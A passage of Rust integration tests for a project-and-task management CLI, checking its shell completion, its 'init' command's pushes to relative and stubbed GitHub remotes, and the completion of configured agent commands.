        assert!(out.status.success(), "{args:?}");
        String::from_utf8(out.stdout).unwrap()
    };
    // the verb
    assert!(line(&["1", ""], None).contains("reap\n"));
    assert!(line(&["1", ""], None).contains("unreap\n"));
    // a project or any task slug, then that project's tasks
    assert_eq!(line(&["2", "sh", ""], None), "a1\nalpha\nb1\nbeta\n");
    assert_eq!(line(&["3", "sh", "alpha", ""], None), "a1\n");
    assert_eq!(line(&["4", "reap", "--yes", "beta", ""], None), "b1\n");
    assert_eq!(line(&["4", "sh", "alpha", "a1", ""], None), "");
    // `task` offers this project's slugs and the projects, never another's
    assert_eq!(
        line(&["2", "task", ""], Some(f.root.join("alpha/a1"))),
        "alpha\nbeta\na1\n"
    );
    // options, from the verb's own definition; raw verbs stop at the first
    assert!(line(&["3", "reap", "alpha", "--"], None).contains("--destroy\n"));
    assert!(line(&["3", "reap", "alpha", "--"], None).contains("--shelf-days\n"));
    assert_eq!(line(&["4", "sh", "alpha", "--x", ""], None), "");
    // `--branch` after a raw verb's first option is the subcommand's, not ours
    assert_eq!(
        line(&["5", "sh", "alpha", "--", "tool", "--branch", ""], None),
        ""
    );
    // `url --all` refuses names; a file where a path is wanted; values of options
    assert_eq!(line(&["3", "url", "--all", ""], None), "");
    assert_eq!(line(&["2", "init", ""], None), ":file\n");
    assert_eq!(line(&["2", "copy", ""], None), ":file\n");
    assert_eq!(line(&["3", "init", "--owner", ""], None), "");
    // the branches a task could resume
    f.git(
        &f.remotes.join("alpha-work"),
        &["checkout", "-q", "-b", "feature"],
    );
    f.push_commit("alpha", "feature", "f.txt");
    f.git(&f.root.join("alpha/.bare"), &["fetch", "-q", "origin"]);
    assert_eq!(
        line(&["4", "task", "alpha", "--branch", ""], None),
        "a1\nfeature\n"
    );
    f.cmd().args(["complete", "line", "x"]).assert().failure();
}

#[test]
fn init_a_new_project_pushes_to_a_relative_remote_and_the_transport_gh_chose() {
    let f = Fixture::new();
    let here = f.tmp.path().join("here");
    f.git(
        f.tmp.path(),
        &[
            "init",
            "-q",
            "--bare",
            here.join("existing.git").to_str().unwrap(),
        ],
    );
    // relative to where the command ran, not to the new project's main/
    f.cmd()
        .current_dir(&here)
        .args(["init", "rel", "--remote", "./existing.git"])
        .assert()
        .success()
        .stderr(contains("pushed main"));
    assert_eq!(
        f.git(&f.root.join("rel/.bare"), &["rev-parse", "main"]),
        f.git(&here.join("existing.git"), &["rev-parse", "main"])
    );
    // gh set to ssh: origin is the ssh URL, and a failed push names it
    f.stub(
        "gh",
        "case \"$1 $2\" in \"api user\") echo someone;; \"repo create\") ;; \"config get\") echo ssh;; *) exit 1;; esac\n",
    );
    f.cmd()
        .args(["init", "viassh"])
        .assert()
        .success()
        .stderr(contains("created git@github.com:someone/viassh.git"))
        .stdout(
            contains("git -C '")
                .and(contains("push -u origin main\n"))
                // the annotation is a comment, so the pasted line runs
                .and(contains("# origin is git@github.com:someone/viassh.git")),
        );

    // a repository made on another host is cloned from that host
    f.stub(
        "gh",
        "case \"$1 $2\" in \"api user\") echo someone;; \"repo create\") echo https://git.example.com/someone/onprem;; \"config get\") echo https;; *) exit 1;; esac\n",
    );
    f.cmd()
        .args(["init", "onprem"])
        .assert()
        .success()
        .stderr(contains(
            "created https://git.example.com/someone/onprem.git",
        ));
}

#[test]
fn complete_offers_agents_as_commands_that_take_what_agent_takes() {
    let f = Fixture::new();
    f.init_project("alpha");
    f.task("alpha", "a1");
    f.write_config(
        "[agents.wizard]\ncommand = \"w\"\n[agents.test]\ncommand = \"t\"\n\
         [projects.alpha.agents.local]\ncommand = \"l\"\n",
    );
    let complete = |args: &[&str]| {
        let out = f.cmd().arg("complete").args(args).assert().success();
        String::from_utf8_lossy(&out.get_output().stdout).into_owned()
    };
    for args in [&["verbs"][..], &["line", "1", "wi"]] {
        let out = complete(args);
        for word in ["agent", "wizard", "local", "test", "agent/test"] {
            assert_eq!(out.lines().filter(|l| *l == word).count(), 1, "{out}");
        }
    }
    for word in ["agent", "wizard", "agent/test"] {
        assert_eq!(complete(&["line", "2", word, ""]), "a1\nalpha\n");
        assert_eq!(complete(&["line", "3", word, "alpha", ""]), "a1\n");
        // what follows the first option is the agent's own
        assert_eq!(complete(&["line", "4", word, "a1", "--branch", ""]), "");
    }
    assert_eq!(complete(&["line", "2", "nobody", ""]), "");
}
